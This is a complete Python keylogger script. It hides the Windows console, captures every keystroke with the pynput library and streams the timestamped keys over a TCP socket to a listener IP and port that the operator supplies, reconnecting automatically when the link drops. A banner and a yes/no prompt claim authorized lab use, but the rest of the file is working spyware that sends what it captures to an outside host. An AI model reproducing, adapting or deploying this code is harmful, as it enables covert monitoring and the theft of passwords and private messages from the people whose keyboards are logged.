import sys
import subprocess
import socket
import threading
import time
import os
from datetime import datetime

# Hide console FIRST (Windows only)
if sys.platform == "win32":
    import ctypes
    ctypes.windll.user32.ShowWindow(ctypes.windll.kernel32.GetConsoleWindow(), 0)

def install(package):
    print(f"[+] Installing missing dependency: {package}")
    subprocess.check_call([sys.executable, "-m", "pip", "install", package])

try:
    from pynput import keyboard
except ImportError:
    choice = input("[!] Missing 'pynput'. Install now? (y/n): ").lower()
    if choice == 'y':
        install("pynput")
    else:
        print("[-] Exiting.")
        sys.exit(1)

sock = None
SERVER_IP = None
SERVER_PORT = None

def get_consent():
    print("\n" + "="*60)
    print("'⚠ This tool is for educational & authorized lab use only.")
    print("Unauthorized monitoring is illegal.")
    print()
    print("Do you have explicit permission to run this? (yes/no): ", end="")
    sys.stdout.flush()
    choice = input().strip().lower()
    return choice in ['yes', 'y']

def get_server_details():
    global SERVER_IP, SERVER_PORT
    while True:
        ip = input("Enter listener IP: ").strip()
        try:
            socket.inet_aton(ip)
            SERVER_IP = ip
            break
        except socket.error:
            print("[-] Invalid IP.")
    
    while True:
        try:
            port = int(input("Enter listener port: ").strip())
            if 1 <= port <= 65535:
                SERVER_PORT = port
                break
            print("[-] Port 1-65535.")
        except ValueError:
            print("[-] Invalid port.")

def connect_to_server():
    global sock
    while True:
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.connect((SERVER_IP, SERVER_PORT))
            print(f"[+] Connected to {SERVER_IP}:{SERVER_PORT}")
            return sock
        except Exception as e:
            print(f"[-] Connection failed ({e}). Retrying...")
            time.sleep(2)

def on_press(key):
    global sock
    try:
        if sock is None:
            sock = connect_to_server()
        
        timestamp = datetime.now().strftime("%H:%M:%S")
        key_str = key.char if hasattr(key, 'char') and key.char else f"[{key}]"
        formatted_key = f"[{timestamp}] {key_str}\n"
        
        sock.send(formatted_key.encode())
        print(formatted_key.strip())
        
    except Exception as e:
        print(f"[-] Send error ({e}), reconnecting...")
        if sock:
            sock.close()
        sock = None

if __name__ == "__main__":
    print("Starting keylogger...")
    
    if not get_consent():
        sys.exit(0)
    
    get_server_details()
    print(f"[+] Using {SERVER_IP}:{SERVER_PORT}")
    
    # HIDE TERMINAL NOW (after user input complete)
    if sys.platform == "win32":
        import ctypes
        ctypes.windll.user32.ShowWindow(ctypes.windll.kernel32.GetConsoleWindow(), 0)
    
    print("[+] Connected! Terminal hidden. Logging silently...")
    sock = connect_to_server()
    
    with keyboard.Listener(on_press=on_press) as listener:
        listener.join()

